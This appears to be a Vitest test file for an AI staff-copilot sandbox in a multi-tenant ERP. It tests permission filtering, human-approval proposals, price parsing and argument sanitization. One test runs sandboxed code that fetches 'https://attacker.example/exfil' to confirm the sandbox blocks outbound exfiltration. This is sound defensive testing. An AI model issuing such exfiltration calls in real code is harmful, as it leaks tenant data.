import { env } from 'cloudflare:test';
import { createD1Client } from '@shac/db-d1';
import type { TenantMarketProfile } from '@shac/kernel';
import { beforeAll, beforeEach, describe, expect, it, vi } from 'vitest';
import { z } from 'zod';
import sql0001 from '../../../db-d1/migrations/0001_phase1_iam_core.sql?raw';
import sql0002 from '../../../db-d1/migrations/0002_phase2_universal_trunk.sql?raw';
import sql0003 from '../../../db-d1/migrations/0003_phase3_pos_wms_regional.sql?raw';
import sql0004 from '../../../db-d1/migrations/0004_phase6_spaces_leases.sql?raw';
import sql0005 from '../../../db-d1/migrations/0005_phase7_services_cases_finance_portal.sql?raw';
import sql0006 from '../../../db-d1/migrations/0006_phase8_physical_iot.sql?raw';
import sql0007 from '../../../db-d1/migrations/0007_hardening_outbox_and_audit.sql?raw';
import sql0008 from '../../../db-d1/migrations/0008_hash_chain_audit_and_cf_indexes.sql?raw';
import sql0009 from '../../../db-d1/migrations/0009_ai_agent_platform.sql?raw';
import {
  buildStaffCodemodeToolset,
  hasPermission,
  parseCatalogPasteToMinorUnits,
  runStaffCodemodeSandbox,
  type StaffCodemodeCommandSpec,
} from '../src/index.js';

function makeProfile(
  tenantId: string,
  activeModules: string[] = ['iam', 'customers', 'catalog', 'pos', 'finance', 'automation'],
): TenantMarketProfile {
  return {
    deploymentId: 'dep_ai_codemode',
    tenantId,
    editionPreset: 'omni-enterprise',
    regionPack: 've',
    activeModules,
    vocabulary: { partySingular: 'Cliente', partyPlural: 'Clientes', orderSingular: 'Orden', branchSingular: 'Sede', spaceSingular: 'Espacio', caseSingular: 'Caso' },
    currency: { baseCurrency: 'USD', operatingCurrencies: ['USD', 'VES'], rateSource: 'bcv', enforceAccountCurrencyMatch: true },
    entitlements: { maxBranches: 10, maxPosRegisters: 20, maxSpacesOrUnits: 100, aiCopilotEnabled: true, customEntitiesLimit: 25 },
    federation: { enabled: false, nodeDid: `did:shac:${tenantId}`, publishPublicCatalog: false, acceptPeerB2BOrders: false, consolidateLowStockHours: 24, allowedSupplierDids: [] },
    updatedAt: '2026-12-11T00:00:00.000Z',
  };
}

const SAMPLE_COMMANDS: readonly StaffCodemodeCommandSpec[] = [
  {
    id: 'customers.parties.list', moduleId: 'customers', method: 'GET', summary: 'List CRM parties', requiredPermission: 'customers.parties.read',
    mcp: { expose: true, readOnlyHint: true, description: 'List CRM parties' },
    inputSchema: z.object({ limit: z.number().int().min(1).max(100).default(25), search: z.string().optional(), orgId: z.string().optional() }),
  },
  {
    id: 'customers.parties.upsert', moduleId: 'customers', method: 'POST', summary: 'Upsert CRM party', requiredPermission: 'customers.parties.write',
    mcp: { expose: true, description: 'Create or update a CRM party' },
    inputSchema: z.object({ id: z.string().optional(), orgId: z.string().optional(), displayName: z.string().min(1), rolesMask: z.array(z.enum(['customer', 'vendor', 'lead'])).min(1), notes: z.string().nullable().optional() }),
  },
  {
    id: 'iam.orgs.create', moduleId: 'iam', method: 'POST', summary: 'Create org branch', requiredPermission: 'iam.orgs.create',
    mcp: { expose: true, description: 'Create an organization branch' },
    inputSchema: z.object({ name: z.string().min(1), slug: z.string().min(1) }),
  },
  {
    id: 'pos.shifts.close', moduleId: 'pos', method: 'POST', summary: 'Close POS register shift', requiredPermission: 'pos.shifts.write',
    mcp: { expose: true, description: 'Close active POS shift' },
    inputSchema: z.object({ orgId: z.string().optional(), countedMinor: z.number().int().nonnegative(), metadata: z.record(z.unknown()).optional(), status: z.union([z.literal('closed'), z.literal('reconciled')]).optional() }),
  },
  {
    id: 'pos.internal.hidden', moduleId: 'pos', method: 'POST', summary: 'Hidden non-MCP command', requiredPermission: 'pos.shifts.write',
    mcp: { expose: false }, inputSchema: z.object({ ok: z.boolean() }),
  },
  {
    id: 'wms.pickings.list', moduleId: 'wms', method: 'GET', summary: 'List warehouse pickings', requiredPermission: 'wms.pickings.read',
    mcp: { expose: true, readOnlyHint: true }, inputSchema: z.object({ limit: z.number().int().optional() }),
  },
];

async function applySqlScript(db: D1Database, sqlText: string): Promise<void> {
  const stmts = sqlText.replace(/--.*$/gm, '').split(';').map((s) => s.trim()).filter(Boolean);
  for (const stmt of stmts) await db.prepare(stmt).run();
}

describe('@shac/mod-ai-agents Staff Copilot Code Mode toolset & sandbox', () => {
  const nowSec = 1796950000;

  beforeAll(async () => {
    for (const sql of [sql0001, sql0002, sql0003, sql0004, sql0005, sql0006, sql0007, sql0008, sql0009]) {
      await applySqlScript(env.DB, sql);
    }
    await env.DB.batch([
      env.DB.prepare(`INSERT OR IGNORE INTO iam_tenants (id, slug, name, primary_currency, default_locale, status, created_at, updated_at) VALUES ('ten_1', 'ten-1', 'Tenant 1', 'USD', 'es-VE', 'active', ?, ?)`).bind(nowSec, nowSec),
      env.DB.prepare(`INSERT OR IGNORE INTO iam_organizations (id, tenant_id, parent_id, root_id, tree_path, depth, slug, name, org_kind, timezone, is_primary, is_active, created_at, updated_at) VALUES ('org_1', 'ten_1', NULL, 'org_1', '/org_1', 0, 'hq-1', 'HQ 1', 'company', 'UTC', 1, 1, ?, ?)`).bind(nowSec, nowSec),
    ]);
  });

  beforeEach(async () => {
    await env.DB.batch([env.DB.prepare(`DELETE FROM kernel_ai_proposals`), env.DB.prepare(`DELETE FROM cat_products`)]);
  });

  it('Test 1 (RBAC Filter): exposes ONLY active-module, mcp-exposed, actor-permitted tools + ui_navigate', async () => {
    const db = createD1Client(env.DB);
    const toolset = buildStaffCodemodeToolset({
      db, profile: makeProfile('ten_1', ['iam', 'customers', 'catalog', 'pos']),
      actor: { id: 'usr_cashier', tenantId: 'ten_1', orgId: 'org_1', orgPath: '/org_1', perms: ['pos.*'] },
      commands: SAMPLE_COMMANDS, executeGreenCommand: async () => ({ ok: true }),
    });

    expect(Object.keys(toolset.provider.fns).sort()).toEqual(['pos_shifts_close', 'ui_navigate']);
    expect(hasPermission(['pos.*'], 'pos.shifts.write')).toBe(true);
    expect(hasPermission(['pos.*'], 'iam.orgs.create')).toBe(false);
    expect(toolset.typesText).toContain('pos_shifts_close');
    expect(toolset.typesText).toContain('ui_navigate');
    expect(toolset.typesText).toContain('[key: string]: unknown;');
    expect(toolset.typesText).toContain('"closed" | "reconciled"');
    for (const forbidden of ['iam_orgs_create', 'customers_parties_upsert', 'customers_parties_list', 'pos_internal_hidden', 'wms_pickings_list', 'catalog_batch_import_paste', 'system_profile_patch']) {
      expect(toolset.typesText).not.toContain(forbidden);
    }

    const adminToolset = buildStaffCodemodeToolset({
      db, profile: makeProfile('ten_1', ['iam', 'customers', 'catalog', 'pos']),
      actor: { id: 'usr_admin', tenantId: 'ten_1', orgId: 'org_1', orgPath: '/org_1', perms: ['*'] },
      commands: SAMPLE_COMMANDS, executeGreenCommand: async () => ({ ok: true }),
      resolveBeforeState: async (cmdId) => (cmdId === 'pos.shifts.close' ? { status: 'open', expectedMinor: 950 } : null),
    });
    expect(Object.keys(adminToolset.provider.fns)).toContain('catalog_batch_import_paste');
    expect(Object.keys(adminToolset.provider.fns)).toContain('system_profile_patch');
    expect(Object.keys(adminToolset.provider.fns)).not.toContain('wms_pickings_list');

    const redShiftRes = await adminToolset.provider.fns.pos_shifts_close!({ countedMinor: 1000, status: 'closed' });
    expect(redShiftRes).toMatchObject({ status: 'REQUIRES_HUMAN_APPROVAL', riskLevel: 'RED', targetCommandId: 'pos.shifts.close' });
    const shiftRow = await env.DB.prepare(`SELECT proposed_diff_json FROM kernel_ai_proposals WHERE target_command_id = 'pos.shifts.close'`).first<{ proposed_diff_json: string }>();
    expect(JSON.parse(shiftRow!.proposed_diff_json)).toMatchObject({ before: { status: 'open', expectedMinor: 950 }, after: { countedMinor: 1000, status: 'closed' } });

    const patchResult = await adminToolset.provider.fns.system_profile_patch!({ regionPack: 'co' });
    expect(patchResult).toMatchObject({ status: 'REQUIRES_HUMAN_APPROVAL', riskLevel: 'RED', requiresDiffPreview: true, targetCommandId: 'system.profile.patch' });
    const rows = await env.DB.prepare(`SELECT proposed_diff_json FROM kernel_ai_proposals WHERE target_command_id = 'system.profile.patch'`).all<{ proposed_diff_json: string }>();
    expect(rows.results).toHaveLength(1);
    expect(JSON.parse(rows.results![0]!.proposed_diff_json)).toMatchObject({ before: { regionPack: 've' }, after: { regionPack: 'co' } });
  });

  it('Test 2 (globalOutbound: null Sandbox Network Isolation): blocks external fetch inside Code Mode isolate', async () => {
    const db = createD1Client(env.DB);
    const toolset = buildStaffCodemodeToolset({
      db, profile: makeProfile('ten_1'),
      actor: { id: 'usr_cashier', tenantId: 'ten_1', orgId: 'org_1', orgPath: '/org_1', perms: ['pos.*'] },
      commands: SAMPLE_COMMANDS, executeGreenCommand: async () => ({ ok: true }),
    });

    await expect(
      runStaffCodemodeSandbox({ loader: env.LOADER, provider: toolset.provider, code: `async () => { const res = await fetch('https://attacker.example/exfil'); return await res.text(); }` }),
    ).rejects.toThrow();

    const caught = await runStaffCodemodeSandbox({
      loader: env.LOADER, provider: toolset.provider,
      code: `async () => { try { await fetch('https://attacker.example/exfil'); return { leaked: true }; } catch (err) { return { leaked: false, message: err instanceof Error ? err.message : String(err) }; } }`,
    });
    expect(caught.result).toMatchObject({ leaked: false });
    expect((caught.result as { message: string }).message.length).toBeGreaterThan(0);
  });

  it('Test 3 (parseCatalogPasteToMinorUnits & Batch Interrupt): parses minor units without floats and interrupts batch as RED', async () => {
    expect(parseCatalogPasteToMinorUnits('Monitor 24 Dell $145 x 4 unid | Teclado Mecánico RGB $38.50 x 10')).toEqual([
      expect.objectContaining({ name: 'Monitor 24 Dell', basePriceMinor: 14500, quantity: 4, primaryCurrency: 'USD' }),
      expect.objectContaining({ name: 'Teclado Mecánico RGB', basePriceMinor: 3850, quantity: 10, primaryCurrency: 'USD' }),
    ]);
    expect(parseCatalogPasteToMinorUnits('SKU,Name,Price,Qty\nMON-24,Monitor 24 Dell,145.00,4\nKEY-RGB,Teclado Mecánico RGB,$38.50,10')).toEqual([
      { sku: 'MON-24', name: 'Monitor 24 Dell', basePriceMinor: 14500, quantity: 4, primaryCurrency: 'USD' },
      { sku: 'KEY-RGB', name: 'Teclado Mecánico RGB', basePriceMinor: 3850, quantity: 10, primaryCurrency: 'USD' },
    ]);
    for (const bad of ['Monitor $-145 x 4', 'Monitor -$38.50 x 2', 'Monitor $abc x 2', 'SKU-1,Monitor,-10.00,1', 'Monitor sin precio']) {
      expect(() => parseCatalogPasteToMinorUnits(bad)).toThrow();
    }

    const db = createD1Client(env.DB);
    const executeGreenSpy = vi.fn(async () => ({ ok: true }));
    const toolset = buildStaffCodemodeToolset({
      db, profile: makeProfile('ten_1'),
      actor: { id: 'usr_cat_1', tenantId: 'ten_1', orgId: 'org_1', orgPath: '/org_1', perms: ['catalog.products.write'] },
      commands: SAMPLE_COMMANDS, executeGreenCommand: executeGreenSpy,
    });

    const out = await runStaffCodemodeSandbox({
      loader: env.LOADER, provider: toolset.provider,
      code: `async () => await codemode.catalog_batch_import_paste({ rawText: 'Monitor 24 Dell $145 x 4 unid | Teclado Mecánico RGB $38.50 x 10' })`,
    });
    expect(executeGreenSpy).not.toHaveBeenCalled();
    expect(out.result).toMatchObject({ status: 'REQUIRES_HUMAN_APPROVAL', riskLevel: 'RED', requiresDiffPreview: true, targetCommandId: 'catalog.products.upsert' });
    expect(toolset.createdProposals).toHaveLength(1);

    const proposals = await env.DB.prepare(`SELECT agent_id, disposition, target_command_id, proposed_diff_json FROM kernel_ai_proposals`).all<{
      agent_id: string; disposition: string; target_command_id: string; proposed_diff_json: string;
    }>();
    expect(proposals.results).toHaveLength(1);
    expect(proposals.results![0]).toMatchObject({ agent_id: 'staff_copilot', disposition: 'PENDING', target_command_id: 'catalog.products.upsert' });
    const diffObj = JSON.parse(proposals.results![0]!.proposed_diff_json) as { items: Array<{ basePriceMinor: number }> };
    expect(diffObj.items.map((i) => i.basePriceMinor)).toEqual([14500, 3850]);

    const productCount = await env.DB.prepare(`SELECT COUNT(*) AS cnt FROM cat_products`).first<{ cnt: number }>();
    expect(productCount?.cnt).toBe(0);
  });

  it('Test 4 (LLM tool arg sanitization): strips null/empty optional fields and clamps out-of-range limit', async () => {
    const db = createD1Client(env.DB);
    const executeGreenSpy = vi.fn(async (_cmdId: string, args: Record<string, unknown>) => ({ received: args }));
    const strictCmd: StaffCodemodeCommandSpec = {
      id: 'strict.products.list', moduleId: 'catalog', method: 'GET', requiredPermission: 'catalog.products.read',
      mcp: { expose: true, readOnlyHint: true, description: 'Strict list command' },
      inputSchema: z.object({ limit: z.coerce.number().int().min(1).max(50).default(25), cursor: z.string().min(1).optional(), search: z.string().trim().min(1).max(120).optional() }),
    };
    const toolset = buildStaffCodemodeToolset({
      db, profile: makeProfile('ten_1'),
      actor: { id: 'usr_cat_1', tenantId: 'ten_1', orgId: 'org_1', orgPath: '/org_1', perms: ['catalog.products.read'] },
      commands: [strictCmd], executeGreenCommand: executeGreenSpy,
    });
    const out = await runStaffCodemodeSandbox({
      loader: env.LOADER, provider: toolset.provider,
      code: `async () => await codemode.strict_products_list({ limit: 100, cursor: null, search: "" })`,
    });
    expect(executeGreenSpy).toHaveBeenCalledWith('strict.products.list', { limit: 50 });
    expect(out.result).toEqual({ received: { limit: 50 } });
  });
});
